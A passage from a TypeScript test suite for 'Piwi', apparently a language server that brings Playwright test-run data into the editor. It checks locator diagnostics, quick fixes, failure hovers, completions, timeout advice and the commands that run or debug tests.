    const diags = await waitFor(() => diagnostics.get(uri('src/components/CheckoutButton.vue')));
    expect(diags).toHaveLength(1);
    expect(diags[0]).toMatchObject({
      source: 'Piwi',
      code: 'locator-break',
      severity: 2,
      range: { start: { line: 2, character: 4 }, end: { line: 2, character: 7 } },
    });
    expect(diags[0]!.message).toBe(
      `2 tests find an element by "Pay now" ("Pay now" → "Pay"): getByRole('button', { name: 'Pay now' })`,
    );

    const actions = (await client.sendRequest('textDocument/codeAction', {
      textDocument: { uri: uri('src/components/CheckoutButton.vue') },
      range: diags[0]!.range,
      context: { diagnostics: diags },
    })) as Array<{
      title: string;
      edit: { changes: Record<string, Array<{ newText: string; range: { start: { line: number } } }>> };
    }>;
    expect(actions.map((a) => a.title)).toEqual(['Piwi: update 1 locator in checkout.page.ts']);
    const edits = actions[0]!.edit.changes[uri('tests/pages/checkout.page.ts')]!;
    expect(edits).toEqual([
      expect.objectContaining({
        newText: '  pay = () => this.page.getByRole(\'button\', { name: "Pay" });',
        range: expect.objectContaining({ start: { line: 3, character: 0 } }),
      }),
    ]);

    const hover = (await client.sendRequest('textDocument/hover', {
      textDocument: { uri: uri('src/components/CheckoutButton.vue') },
      position: { line: 2, character: 5 },
    })) as { contents: { value: string } };
    expect(hover.contents.value).toContain("→ `getByRole('button', { name: 'Pay' })`");
  });

  test('a rename the locators still match is not a warning', async () => {
    await open('src/components/CheckoutButton.vue', COMPONENT.replace('Pay now', 'Pay now!'), 2);
    const diags = await waitFor(() => diagnostics.get(uri('src/components/CheckoutButton.vue')));
    expect(diags).toEqual([]);
  });

  test('flags a brittle locator in a page object, with the stored stable alternative as the fix', async () => {
    await open('tests/pages/checkout.page.ts', PAGE_OBJECT);
    const diags = await waitFor(() => diagnostics.get(uri('tests/pages/checkout.page.ts')));
    const brittle = diags.find((d) => d.code === 'brittle')!;
    expect(brittle).toMatchObject({ severity: 2, range: { start: { line: 4, character: 24 } } });
    expect(brittle.message).toMatch(/^Brittle: .* · 1 test$/);
    const actions = (await client.sendRequest('textDocument/codeAction', {
      textDocument: { uri: uri('tests/pages/checkout.page.ts') },
      range: brittle.range,
      context: { diagnostics: [brittle] },
    })) as Array<{ title: string; edit: { changes: Record<string, Array<{ newText: string }>> } }>;
    expect(actions[0]!.title).toBe("Piwi: use getByRole('row', { name: /Mug/ }) (as of the last passing run)");
    expect(actions[0]!.edit.changes[uri('tests/pages/checkout.page.ts')]![0]!.newText).toBe(
      "  row = () => this.page.getByRole('row', { name: /Mug/ });",
    );

    const hover = (await client.sendRequest('textDocument/hover', {
      textDocument: { uri: uri('tests/pages/checkout.page.ts') },
      position: { line: 3, character: 30 },
    })) as { contents: { value: string } };
    expect(hover.contents.value).toContain("**`getByRole('button', { name: 'Pay now' })`** · 2 tests · click");
    expect(hover.contents.value).toContain('Pages: `/checkout`');
  });

  test('lists the latest run’s failures at their failing line, with the heal, the trace and the page', async () => {
    const all = await waitFor(() => diagnostics.get(uri('tests/pages/checkout.page.ts')));
    const failure = all.find((d) => d.code === 'ci-failure')!;
    expect(failure).toMatchObject({
      severity: 1,
      source: 'Piwi',
      message: "locator('.cart-row').nth(2) was not found (removes a row, run #41)",
      range: { start: { line: 4, character: 2 } },
      codeDescription: { href: `${url}/test-run-cases/900` },
    });
    const actions = (await client.sendRequest('textDocument/codeAction', {
      textDocument: { uri: uri('tests/pages/checkout.page.ts') },
      range: failure.range,
      context: { diagnostics: [failure] },
    })) as Array<{
      title: string;
      edit?: { changes: Record<string, Array<{ newText: string }>> };
      command?: { command: string; arguments: unknown[] };
    }>;
    // A quick fix edits: running the test, its trace, its context and its page are the failure node's.
    expect(actions.map((a) => a.title)).toEqual([
      "Piwi: heal with getByRole('row', { name: /Mug/ })",
      'Piwi: apply the fix plan (1 file), then run its verification',
    ]);
    const apply = actions[1] as unknown as {
      edit: { changes: Record<string, Array<{ newText: string }>> };
      command: { command: string; arguments: unknown[] };
    };
    expect(apply.edit.changes[uri('tests/pages/checkout.page.ts')]![0]!.newText).toBe(
      PAGE_OBJECT.replace("this.page.locator('.cart-row').nth(2)", "this.page.getByRole('row').nth(2)"),
    );
    expect(apply.command).toEqual({
      title: 'Run the verification',
      command: 'piwi.runCommand',
      arguments: [
        // A run nobody attends, which the client asks the service to follow.
        {
          cwd: dir,
          command: 'npx playwright test tests/checkout.spec.ts:3',
          env: { PIWI_ORIGIN: 'editor' },
          follow: true,
        },
      ],
    });
    // The context is gathered once the failure node's Copy context for agent is picked.
    const gathered = (await client.sendRequest('piwi/agentContext', {
      uri: uri('tests/pages/checkout.page.ts'),
      executionId: 900,
    })) as {
      text: string;
    };
    const context = gathered.text.split('\n');
    expect(context.slice(0, 3)).toEqual([
      '# Failing test: removes a row',
      '',
      "locator('.cart-row').nth(2) was not found",
    ]);
    expect(context).toContain("Replace the failing locator with `getByRole('row', { name: /Mug/ })`:");
    expect(context).toContain('# Fix plan — Cart row not found');
    expect(actions[0]!.edit!.changes[uri('tests/pages/checkout.page.ts')]![0]!.newText).toBe(
      "  row = () => this.page.getByRole('row', { name: /Mug/ });",
    );
    // A client that previews annotated edits gets the plan as a confirmed change; this one does not.
    expect(JSON.stringify(actions[1])).not.toContain('annotationId');

    const hover = (await client.sendRequest('textDocument/hover', {
      textDocument: { uri: uri('tests/pages/checkout.page.ts') },
      position: { line: 4, character: 30 },
    })) as { contents: { value: string } };
    // The diagnostic on this line says what failed and why: the hover gives the detail, then the failure's page.
    expect(hover.contents.value).not.toContain('**CI failure**');
    expect(hover.contents.value).toMatch(/^```text\nError: locator\.click: Timeout 5000ms exceeded\./);
    expect(hover.contents.value).toContain(`\n\n[Open in dashboard](${url}/test-run-cases/900)`);
    expect(hover.contents.value).toMatch(/!\[Failure screenshot\]\(file:\/\/.*900\.png\)/);
    expect(hover.contents.value).toContain(
      'Known issue: [SHOP-12 Cart rows missing](https://jira.test/browse/SHOP-12) · In Progress',
    );
    // Over the line's indentation, outside the diagnostic's range, the editor shows no diagnostic: the hover says it.
    const indented = (await client.sendRequest('textDocument/hover', {
      textDocument: { uri: uri('tests/pages/checkout.page.ts') },
      position: { line: 4, character: 0 },
    })) as { contents: { value: string } };
    expect(indented.contents.value).toMatch(
      new RegExp(
        `^\\*\\*CI failure\\*\\* · \\[removes a row\\]\\(${url}/test-run-cases/900\\) · run #41\n\nlocator\\('`,
      ),
    );
    expect(hover.contents.value).toContain("**`locator('.cart-row').nth(2)`**");

    const trace = (await client.sendRequest('piwi/trace', {
      uri: uri('tests/pages/checkout.page.ts'),
      executionId: 900,
    })) as TraceResult;
    expect(trace.cwd).toBe(dir);
    expect(fs.readFileSync(trace.path, 'utf-8')).toBe('PK-stub');
    expect(trace.command).toBe(`npx playwright show-trace "${trace.path}"`);
  });

  test('reports the run status, and pushes it when it changes', async () => {
    const status = (await client.sendRequest('piwi/runStatus')) as RunStatusResult;
    expect(status.contexts).toEqual([
      {
        root: dir,
        branch: 'main',
        checkedOut: 'main',
        run: expect.objectContaining({
          id: 41,
          status: 'failed',
          statusText: 'failed',
          failedTests: 1,
          url: `${url}/test-runs/41`,
        }),
        failures: 1,
        failingTests: 1,
        alarm: false,
        resolved: 0,
        overlays: 0,
        live: null,
        // This instance has no event stream: the run is read every minute.
        stream: 'polling',
        updatedAt: expect.any(String),
        // The fixture installs no reporter.
        reporterVersion: null,
        // An instance that does not say what launched the run.
        baseline: { choice: { kind: 'ladder' }, label: 'run #41 on main' },
        branches: ['main'],
      },
    ]);
    expect(runStatuses[runStatuses.length - 1]).toEqual(status);
  });

  test('lists the failures where they show, with their run, for clients that list them natively', async () => {
    const failures = (await client.sendRequest('piwi/failures')) as FailuresResult;
    expect(failures).toEqual({
      items: [
        {
          uri: uri('tests/pages/checkout.page.ts'),
          root: dir,
          line: 4,
          title: 'removes a row',
          headline: "locator('.cart-row').nth(2) was not found",
          executionId: 900,
          runId: 41,
          url: `${url}/test-run-cases/900`,
          hasTrace: true,
          source: 'ci',
          state: 'failing',
          browserName: null,
          file: 'tests/rows.spec.ts',
          status: 'failed',
          testCaseId: 3,
          clusterId: 77,
          clusterTitle: null,
          owner: null,
          isNew: false,
          // Its test's line and Verify ×3, by the one test of its spec titled as it failed.
          test: { uri: uri('tests/rows.spec.ts'), line: 3 },
          verify: {
            uri: uri('tests/rows.spec.ts'),
            root: dir,
            testIds: [],
            locations: ['tests/rows.spec.ts:4'],
            repeat: 3,
          },
          // Debug with Piwi: the dashboard's Debug in my editor run of its spec, stopping at the page object's line.
          debug: {
            uri: uri('tests/rows.spec.ts'),
            root: dir,
            testIds: [],
            debug: {
              stop: { uri: uri('tests/pages/checkout.page.ts'), line: 4 },
              title: 'removes a row',
              project: null,
              execution: 900,
            },
          },
          duration: 5012,
          hasScreenshot: true,
          // File an issue, on its cluster; its test has a flake suspect no experiment tested.
          fileIssue: true,
          untestedSuspects: true,
        },
      ],
      run: {
        id: 41,
        branch: 'main',
        status: 'failed',
        startTime: '2026-09-27T10:00:00.000Z',
        totalTests: 3,
        passedTests: 1,
        failedTests: 1,
        flakyTests: 1,
        skippedTests: 0,
        url: `${url}/test-runs/41`,
        own: false,
      },
      overlays: [],
      baseline: { choice: { kind: 'ladder' }, label: 'run #41 on main' },
      updatedAt: expect.any(String),
      grouping: 'file',
      tree: [expect.objectContaining({ key: 'run', label: 'Run #41 · CI · main · 1 failing' })],
      runLabel: 'Run #41 · CI · main · 1 failing',
      failing: 1,
      rerun: [{ uri: uri('tests/pages/checkout.page.ts'), root: dir, testIds: [3] }],
      view: { state: 'failures', message: null, links: [] },
    });
    expect(failures.tree[0]!.children.map((group) => [group.key, group.children.map((leaf) => leaf.key)])).toEqual([
      ['group:file:tests/rows.spec.ts', ['failure:900']],
      ['flaky', ['flaky:1\nchromium']],
    ]);
    // The flaky test at its test(…) line as the spec stands, its result's page one click away.
    expect(failures.tree[0]!.children[1]!.children[0]).toMatchObject({
      kind: 'flaky',
      uri: uri('tests/checkout.spec.ts'),
      line: 2,
      url: `${url}/test-run-cases/950`,
      description: 'tests/checkout.spec.ts:3 · chromium · passed on retry 1 · flaky 18%',
    });
    // Its Flake Lab line in the hover, and what looks into it in its menu: the lens's commands, in its order.
    const flaky = failures.tree[0]!.children[1]!.children[0]!;
    expect(flaky.tooltip).toContain('Flake Lab: flaky 18% · top suspect: slow GET /api/cart (reproduced 7 of 10)');
    expect(flaky.actions?.map((a) => [a.title, a.command])).toEqual([
      ['Open its Flakiness tab', 'piwi.openInDashboard'],
      ['Reproduce this flake', 'piwi.runCommand'],
      ['Verify the flake fix', 'piwi.runCommand'],
    ]);
    // File an issue looks for a ticket when asked: this failure's cluster has one, which it names.
    const at = uri('tests/pages/checkout.page.ts');
    expect(await client.sendRequest('piwi/fileIssue', { uri: at, executionId: 900 })).toEqual({
      url: null,
      message: 'Piwi: an issue is filed for this failure already: SHOP-12 Cart rows missing.',
      issueUrl: 'https://jira.test/browse/SHOP-12',
    });
    expect(await client.sendRequest('piwi/fileIssue', { uri: at, executionId: 1 })).toEqual({
      url: null,
      message: 'Piwi: this failure is no longer in the latest run.',
      issueUrl: null,
    });
  });

  test('groups the failures as the client last asked, for the failures it pushes too', async () => {
    const byCluster = (await client.sendRequest('piwi/failures', { grouping: 'cluster' })) as FailuresResult;
    expect(byCluster.grouping).toBe('cluster');
    expect(byCluster.tree[0]!.children.map((group) => [group.key, group.label])).toEqual([
      ['group:cluster:77', 'Cluster #77'],
      ['flaky', 'Flaky in this run'],
    ]);
    const kept = (await client.sendRequest('piwi/failures')) as FailuresResult;
    expect(kept.grouping).toBe('cluster');
    const back = (await client.sendRequest('piwi/failures', { grouping: 'file' })) as FailuresResult;
    expect(back.grouping).toBe('file');
    expect(((await client.sendRequest('piwi/failures', { grouping: 'folder' })) as FailuresResult).grouping).toBe(
      'file',
    );
  });

  test('reads a run id typed for A run by id…', async () => {
    expect(await client.sendRequest('piwi/runId', { text: ' #118 ' })).toEqual({ runId: 118 });
    expect(await client.sendRequest('piwi/runId', { text: '2147483648' })).toEqual({ runId: null });
  });

  test('gives a failure’s context for an agent', async () => {
    const answer = (await client.sendRequest('piwi/agentContext', {
      uri: uri('tests/rows.spec.ts'),
      executionId: 900,
    })) as AgentContextResult;
    expect(answer.text).toMatch(/^# Failing test: removes a row\n\nlocator\('\.cart-row'\)\.nth\(2\) was not found/);
    expect(answer.text).toContain("Replace the failing locator with `getByRole('row', { name: /Mug/ })`");
    expect(
      await client.sendRequest('piwi/agentContext', { uri: uri('tests/rows.spec.ts'), executionId: 1 }),
    ).toBeNull();
  });

  test('renders a flow recorded in Piwi Picker as the body of a test', async () => {
    const target = {
      tagName: 'button',
      role: 'button',
      accessibleName: 'Pay now',
      testId: null,
      text: 'Pay now',
      alternatives: [{ locator: "getByRole('button', { name: 'Pay now' })", method: 'getByRole', score: 90 }],
    };
    const session = buildSession(
      [
        {
          action: 'goto',
          target: null,
          value: 'https://shop.test/cart',
          redacted: false,
          pageUrl: 'https://shop.test/cart',
          timestamp: 1,
        },
        { action: 'click', target, value: null, redacted: false, pageUrl: 'https://shop.test/cart', timestamp: 2 },
      ],
      1_000,
    );
    const rendered = (await client.sendRequest('piwi/renderSteps', {
      uri: uri('tests/checkout.spec.ts'),
      steps: toStepsDocument(session),
    })) as RenderStepsResult;
    expect(rendered.warnings).toEqual([]);
    expect(rendered.code).not.toContain('import');
    expect(rendered.code).toContain("await page.getByRole('button', { name: 'Pay now' }).click();");

    const invalid = (await client.sendRequest('piwi/renderSteps', {
      uri: uri('tests/checkout.spec.ts'),
      steps: 'x',
    })) as RenderStepsResult;
    expect(invalid).toEqual({ code: '', warnings: ['not valid JSON'] });
  });

  test('offers Piwi’s MCP server with the connection it has', async () => {
    const mcp = (await client.sendRequest('piwi/mcp')) as McpServersResult;
    expect(mcp.servers).toEqual([
      { label: `Piwi (${new URL(url).host})`, url: `${url}/mcp`, headers: {}, authorization: 'none' },
    ]);
  });

  test('completes page. with the chains the suite uses on the pages this file’s tests visit', async () => {
    const text = SPEC.replace('async ({ page }) => {}', 'async ({ page }) => {\n  await page.get\n}');
    await open('tests/checkout.spec.ts', text);
    const items = (await client.sendRequest('textDocument/completion', {
      textDocument: { uri: uri('tests/checkout.spec.ts') },
      position: { line: 3, character: '  await page.get'.length },
    })) as Array<{ label: string; detail: string; textEdit: { range: { start: { character: number } } } }>;
    expect(items.map((i) => i.label)).toEqual([
      "getByRole('button', { name: 'Pay now' })",
      "locator('.cart-row').nth(2)",
    ]);
    expect(items[0]!.detail).toBe('2 tests · /checkout');
    expect(items[1]!.detail).toMatch(/^1 test · \/checkout · brittle: /);
    expect(items[0]!.textEdit.range.start.character).toBe('  await page.'.length);
  });

  /** The completion items at a position of an open document. */
  const completionAt = (file: string, line: number, character: number, triggerCharacter?: string) =>
    client.sendRequest('textDocument/completion', {
      textDocument: { uri: uri(file) },
      position: { line, character },
      ...(triggerCharacter ? { context: { triggerKind: 2, triggerCharacter } } : {}),
    }) as Promise<Array<{ label: string; textEdit: { newText: string; range: { start: { character: number } } } }>>;

  test('completes another page fixture of the test, adminPage., with the same chains', async () => {
    const text = SPEC.replace('async ({ page }) => {}', 'async ({ adminPage }) => {\n  await adminPage.\n}');
    await open('tests/checkout.spec.ts', text);
    const items = await completionAt('tests/checkout.spec.ts', 3, '  await adminPage.'.length, '.');
    expect(items.map((i) => i.textEdit.newText)).toEqual([
      "getByRole('button', { name: 'Pay now' })",
      "locator('.cart-row').nth(2)",
    ]);
    expect(items[0]!.textEdit.range.start.character).toBe('  await adminPage.'.length);
  });

  test('completes this.page. in a page object', async () => {
    await open('tests/pages/checkout.page.ts', PAGE_OBJECT);
    const line = PAGE_OBJECT.split('\n')[3]!;
    const character = line.indexOf('this.page.') + 'this.page.'.length;
    const items = await completionAt('tests/pages/checkout.page.ts', 3, character, '.');
    expect(items.map((i) => i.label)).toEqual([
      "getByRole('button', { name: 'Pay now' })",
      "locator('.cart-row').nth(2)",
    ]);
  });

  test('completes expect( with the chains on the page in use there', async () => {
    const text = SPEC.replace('async ({ page }) => {}', 'async ({ page }) => {\n  await expect(\n}');
    await open('tests/checkout.spec.ts', text);
    const items = await completionAt('tests/checkout.spec.ts', 3, '  await expect('.length, '(');
    expect(items.map((i) => i.label)).toEqual([
      "page.getByRole('button', { name: 'Pay now' })",
      "page.locator('.cart-row').nth(2)",
    ]);
    expect(items[0]!.textEdit).toMatchObject({
      newText: "page.getByRole('button', { name: 'Pay now' })",
      range: { start: { character: '  await expect('.length } },
    });
  });

  test('offers no chain after an unrelated member or call', async () => {
    const text = SPEC.replace('async ({ page }) => {}', 'async ({ page }) => {\n  foo.\n  console.log(\n}');
    await open('tests/checkout.spec.ts', text);
    expect(await completionAt('tests/checkout.spec.ts', 3, '  foo.'.length, '.')).toEqual([]);
    expect(await completionAt('tests/checkout.spec.ts', 4, '  console.log('.length, '(')).toEqual([]);
  });

  test('advises on a test whose timeout could be tighter, and fixes it', async () => {
    const text = SPEC.replace('async ({ page }) => {}', 'async ({ page }) => {\n  test.slow();\n}');
    await open('tests/checkout.spec.ts', text, 5);
    const diags = await waitFor(() => diagnostics.get(uri('tests/checkout.spec.ts')));
    const advice = diags.find((d) => d.code === 'timeout')!;
    expect(advice).toMatchObject({ severity: 3, range: { start: { line: 2 } } });
    expect(advice.message).toBe('test.slow() is no longer needed: its p95 is 4.1 s against a 90 s timeout');
    const actions = (await client.sendRequest('textDocument/codeAction', {
      textDocument: { uri: uri('tests/checkout.spec.ts') },
      range: advice.range,
      context: { diagnostics: [advice] },
    })) as Array<{
      title: string;
      edit: {
        changes: Record<string, Array<{ newText: string; range: { start: { line: number }; end: { line: number } } }>>;
      };
    }>;
    expect(actions[0]!.title).toBe('Piwi: remove test.slow()');
    expect(actions[0]!.edit.changes[uri('tests/checkout.spec.ts')]).toEqual([
      { range: { start: { line: 3, character: 0 }, end: { line: 4, character: 0 } }, newText: '' },
    ]);
  });

  test('advises on the timeout of a test only, not on another of its title in other describe blocks', async () => {
    await open('tests/described.spec.ts', DESCRIBED);
    const diags = await waitFor(() => {
      const published = diagnostics.get(uri('tests/described.spec.ts'));
      return published?.some((d) => d.code === 'timeout') ? published : undefined;
    });
    expect(diags.filter((d) => d.code === 'timeout')).toEqual([
      expect.objectContaining({
        range: expect.objectContaining({ start: { line: 5, character: 2 } }),
        data: { testCaseId: 12, line: 5 },
      }),
    ]);
    await client.sendNotification('textDocument/didClose', { textDocument: { uri: uri('tests/described.spec.ts') } });
  });

  test('says each test’s latest result in the dashboard’s words, and no pass rate without a passed or failed run', async () => {
    const skipped = [
      "import { test } from '@playwright/test';",
      "test('pays', async () => {});",
      "test('refunds', async () => {});",
      "test('ships', async () => {});",
      "test('voids', async () => {});",
      "test('holds', async () => {});",
      '',
    ].join('\n');
    await open('tests/skipped.spec.ts', skipped);
    const spec = (await client.sendRequest('piwi/fileSummary', { uri: uri('tests/skipped.spec.ts') })) as FileSummary;
    expect(spec.lines.map((l) => [l.line, l.title, l.status])).toEqual([
      [1, 'skipped in its latest run · no pass rate (no passed or failed run)', 'skipped'],
      [2, 'never run', 'unknown'],
      [3, "didn't run in its latest run · passed 2 of 2 runs", 'unknown'],
      [4, 'no recent result', 'unknown'],
      [5, 'flaky in recent runs · passed 4 of 4 runs', 'flaky'],
    ]);
    await client.sendNotification('textDocument/didClose', { textDocument: { uri: uri('tests/skipped.spec.ts') } });
  });

  test('advises on the timeout of the only case of a title when its describe blocks do not read', async () => {
    await open('tests/unread.spec.ts', UNREAD);
    const diags = await waitFor(() => {
      const published = diagnostics.get(uri('tests/unread.spec.ts'));
      return published?.some((d) => d.code === 'timeout') ? published : undefined;
    });
    expect(diags.filter((d) => d.code === 'timeout')).toEqual([
      expect.objectContaining({
        range: expect.objectContaining({ start: { line: 3, character: 2 } }),
        data: { testCaseId: 21, line: 3 },
      }),
    ]);
    await client.sendNotification('textDocument/didClose', { textDocument: { uri: uri('tests/unread.spec.ts') } });
  });

  test('completes the project’s functions for this file’s pages, and piwi: annotations and tags', async () => {
    fs.writeFileSync(path.join(dir, 'CODEOWNERS'), '* @acme/web\ntests/ @acme/qa qa@acme.test\n');
    const text = [
      "import { test } from '@playwright/test';",
      '',
      "test('pays', { tag: ['@sm'], annotation: { type: 'piwi:owner', description: '@' } }, async ({ page }) => {",
      '  ',
      '});',
      '',
    ].join('\n');
    await open('tests/checkout.spec.ts', text, 6);
    const at = (line: number, character: number) =>
      client.sendRequest('textDocument/completion', {
        textDocument: { uri: uri('tests/checkout.spec.ts') },
        position: { line, character },
      }) as Promise<Array<{ label: string; textEdit: { newText: string } }>>;
    const functions = await at(3, 2);
    expect(functions.map((i) => [i.label, i.textEdit.newText])).toEqual([
      ['checkoutPage.pay', 'await checkoutPage.pay(${1:amount})'],
    ]);
    const line = text.split('\n')[2]!;
    expect((await at(2, line.indexOf("'@sm'") + 4)).map((i) => i.label)).toEqual(['@checkout', '@smoke']);
    expect((await at(2, line.indexOf("'piwi:owner'") + 1)).map((i) => i.label)).toEqual([
      'piwi:owner',
      'piwi:priority',
      'piwi:feature',
      'piwi:link',
    ]);
    expect((await at(2, line.indexOf("'@'") + 2)).map((i) => i.label)).toEqual([
      '@acme/qa',
      '@acme/web',
      'qa@acme.test',
    ]);
  });

  test('lists the saved selections and the command that runs one', async () => {
    const selections = (await client.sendRequest('piwi/selections', { uri: uri('tests/checkout.spec.ts') })) as {
      items: unknown[];
    };
    expect(selections.items).toEqual([
      { key: 'smoke', name: 'Smoke', count: 1, includesFile: true },
      { key: 'failed', name: 'failed', count: 1, includesFile: false },
    ]);
    const selection = (await client.sendRequest('piwi/runSelection', {
      uri: uri('tests/checkout.spec.ts'),
      key: 'smoke',
    })) as RunCommand;
    expect(selection).toEqual({
      cwd: dir,
      command: 'npx playwright test tests/checkout.spec.ts:3',
      args: ['tests/checkout.spec.ts:3'],
      env: {
        PIWI_ORIGIN: 'editor',
        PIWI_ORIGIN_REF: selection.ref,
        PIWI_RUN_CHANNEL: RECORD_CHANNEL,
        PIWI_RECORD_CHANNEL: RECORD_CHANNEL,
      },
      ref: expect.stringMatching(/^ed-[0-9a-f]{8}$/),
      name: 'checkout.spec.ts:3',
    });
  });

  test('summarizes a page object, a spec and an application file', async () => {
    const pageObject = (await client.sendRequest('piwi/fileSummary', {
      uri: uri('tests/pages/checkout.page.ts'),
    })) as FileSummary;
    expect(pageObject.lines.map((l) => [l.line, l.title])).toEqual([
      [3, '2 tests · click · 1 flaky'],
      [4, '1 test · click · 1 failing'],
    ]);
    expect(pageObject.lines[0]!.command).toMatchObject({ command: 'piwi.runTests', arguments: [{ testIds: [1, 2] }] });

    const spec = (await client.sendRequest('piwi/fileSummary', { uri: uri('tests/checkout.spec.ts') })) as FileSummary;
    expect(spec.file?.title).toBe('1 test in Piwi');
    expect(spec.lines).toEqual([
      {
        line: 2,
        title:
          'passed in its latest run · passed 48 of 50 runs · quarantined 5 d · 3/10 passes toward release · flaky score 42 · 12 CI min wasted · timing · in Smoke',
        command: { title: 'Open in dashboard', command: 'piwi.openInDashboard', arguments: [`${url}/test-cases/1`] },
        // The document as the earlier tests left it: the test's body spans two more lines.
        status: 'passed',
        endLine: 4,
        testCaseId: 1,
        actions: expect.any(Array),
      },
      {
        line: 2,
        title: 'flaky 18% · top suspect: slow GET /api/cart (reproduced 7 of 10)',
        command: {
          title: 'Open its Flakiness tab',
          command: 'piwi.openInDashboard',
          arguments: [`${url}/test-cases/1?tab=flakiness`],
        },
      },
      {
        line: 2,
        title: 'Reproduce this flake',
        command: {
          title: 'Reproduce this flake',
          command: 'piwi.runCommand',
          arguments: [
            { cwd: dir, command: 'npx @piwitests/reporter flake 1', env: { PIWI_ORIGIN: 'editor' }, follow: true },
          ],
        },
      },
      {
        line: 2,
        title: 'Verify the flake fix',
        command: {
          title: 'Verify the flake fix',
          command: 'piwi.runCommand',
          arguments: [
            {
              cwd: dir,
              command: 'npx @piwitests/reporter flake verify 1',
              env: { PIWI_ORIGIN: 'editor' },
              follow: true,
            },
          ],
        },
      },
    ]);

    // The gutter's actions, in their groups: Run and Verify ×3 at the test's line, Record steps in its body, the test in
    // the dashboard, then the Flake Lab commands of its line.
    const actions = spec.lines[0]!.actions!;
    expect(actions.map((a) => [a.group, a.title, a.kind])).toEqual([
      ['run', 'Run with Piwi', 'run'],
      ['run', 'Debug with Piwi', 'debug'],
      ['run', 'Verify ×3 with Piwi', 'verify'],
      ['record', 'Record steps in this test…', undefined],
      ['evidence', 'Open in dashboard', undefined],
      ['lab', 'Reproduce this flake', undefined],
      ['lab', 'Verify the flake fix', undefined],
    ]);
    expect(actions.map((a) => a.section)).toEqual(['', '', '', 'Record', 'Evidence', 'Flake Lab', 'Flake Lab']);
    expect(actions[3]!.command).toEqual({
      title: 'Record steps in this test…',
      command: 'piwi.record',
      arguments: [uri('tests/checkout.spec.ts'), spec.lines[0]!.endLine! - 1],
    });
    // A test that passed debugs headed, holding its failures.
    expect(actions[1]!.command.arguments).toEqual([
      { uri: uri('tests/checkout.spec.ts'), testIds: [1], headed: true, holdFailures: true, debugging: true },
    ]);
    expect(actions[2]!.command.arguments).toEqual([
      { uri: uri('tests/checkout.spec.ts'), testIds: [], locations: ['tests/checkout.spec.ts:3'], repeat: 3 },
    ]);

    const app = (await client.sendRequest('piwi/fileSummary', {
      uri: uri('src/components/CheckoutButton.vue'),
    })) as FileSummary;
    expect(app.file?.title).toBe('Reached by 2 tests · 1 flaky');
    const page = (await client.sendRequest('piwi/fileSummary', { uri: uri('app/pages/checkout.vue') })) as FileSummary;
    expect(page.file?.title).toBe('Page /checkout: 3 tests act on it · 2 locators · 1 brittle · 1 failing · 1 flaky');
    expect(page.file?.command).toMatchObject({ command: 'piwi.runTests', arguments: [{ testIds: [1, 2, 3] }] });
    const none = (await client.sendRequest('piwi/fileSummary', { uri: uri('src/unreached.ts') })) as FileSummary;
    expect(none).toEqual({ file: null, lines: [] });
  });

  test('marks where and why a test failed, with its evidence among the test’s actions', async () => {
    const spec = (await client.sendRequest('piwi/fileSummary', { uri: uri('tests/rows.spec.ts') })) as FileSummary;
    const evidence = { uri: uri('tests/rows.spec.ts'), executionId: 900 };
    expect(spec.lines).toEqual([
      expect.objectContaining({
        line: 3,
        status: 'failed',
        endLine: 7,
        testCaseId: 3,
        failure: {
          line: 6,
          headline: "locator('.cart-row').nth(2) was not found",
          message:
            "Error: locator.click: Timeout 5000ms exceeded.\nCall log:\n  - waiting for locator('.cart-row').nth(2)",
          executionId: 900,
          url: `${url}/test-run-cases/900`,
          state: 'failing',
          // The diagnostic is on the page object's line, not on this call of it.
          diagnosed: false,
        },
      }),
      {
        problem: true,
        line: 6,
        title: "✗ Failed here · locator('.cart-row').nth(2) was not found",
        command: {
          title: 'Open the failure in the dashboard',
          command: 'piwi.openInDashboard',
          arguments: [`${url}/test-run-cases/900`],
        },
      },
      {
        problem: true,
        line: 6,
        title: 'Run with Piwi',
        command: {
          title: 'Run with Piwi',
          command: 'piwi.runTests',
          arguments: [{ uri: uri('tests/rows.spec.ts'), testIds: [3] }],
        },
      },
    ]);

    // The spec's line in the failing call chain shows the failure, with the message and the chain.
    const hover = (await client.sendRequest('textDocument/hover', {
      textDocument: { uri: uri('tests/rows.spec.ts') },
      position: { line: 6, character: 10 },
    })) as { contents: { value: string } };
    expect(hover.contents.value).toContain(`**CI failure** · [removes a row](${url}/test-run-cases/900) · run #41`);
    // No diagnostic is on this line: the hover says why, as the lens above it does.
    expect(hover.contents.value).toContain("\n\nlocator('.cart-row').nth(2) was not found\n\n");
    expect(hover.contents.value).toContain('```text\nError: locator.click: Timeout 5000ms exceeded.\nCall log:');
    expect(hover.contents.value).toContain(
      `Called from [checkout.page.ts:5](${uri('tests/pages/checkout.page.ts')}#L5) ← [rows.spec.ts:7](${uri('tests/rows.spec.ts')}#L7)`,
    );
    const elsewhere = await client.sendRequest('textDocument/hover', {
      textDocument: { uri: uri('tests/rows.spec.ts') },
      position: { line: 5, character: 10 },
    });
    expect(elsewhere).toBeNull();

    const shot = (await client.sendRequest('piwi/screenshot', evidence)) as ScreenshotResult;
    expect(fs.readFileSync(shot.path, 'utf-8')).toBe('PK-stub');
    expect(await client.sendRequest('piwi/screenshot', { ...evidence, executionId: 1 })).toBeNull();
    // A failed test's gutter offers its evidence, which its failing line leaves out, and its context for an agent.
    expect(spec.lines[0]!.actions!.map((a) => a.title)).toEqual(
      expect.arrayContaining(['Open the trace', 'Open the screenshot', 'Open in dashboard', 'Copy context for agent']),
    );
    expect(spec.lines[0]!.actions!.find((a) => a.title === 'Open the trace')!.command).toEqual({
      title: 'Open the trace',
      command: 'piwi.openTrace',
      arguments: [evidence],
    });
    // A failed test debugs as the dashboard's Debug in my editor does: stopping once at the line it failed through.
    expect(spec.lines[0]!.actions!.find((a) => a.kind === 'debug')!.command.arguments).toEqual([
      {
        uri: uri('tests/rows.spec.ts'),
        testIds: [],
        debug: {
          stop: { uri: uri('tests/rows.spec.ts'), line: 6 },
          title: 'removes a row',
          project: null,
          execution: 900,
        },
      },
    ]);
    expect(spec.lines[0]!.actions!.find((a) => a.title === 'Copy context for agent')!.command).toEqual({
      title: 'Copy context for agent',
      command: 'piwi.copyAgentContext',
      arguments: [evidence],
    }); // Steps are recorded after the last line of the test's body, inside it.
    expect(spec.lines[0]!.actions!.find((a) => a.group === 'record')).toEqual({
      group: 'record',
      section: 'Record',
      title: 'Record steps in this test…',
      command: {
        title: 'Record steps in this test…',
        command: 'piwi.record',
        arguments: [uri('tests/rows.spec.ts'), 6],
      },
    });
  });

  test('lists the tests of a file and the command that runs them', async () => {
    const reached = (await client.sendRequest('piwi/testsForFile', {
      uri: uri('src/components/CheckoutButton.vue'),
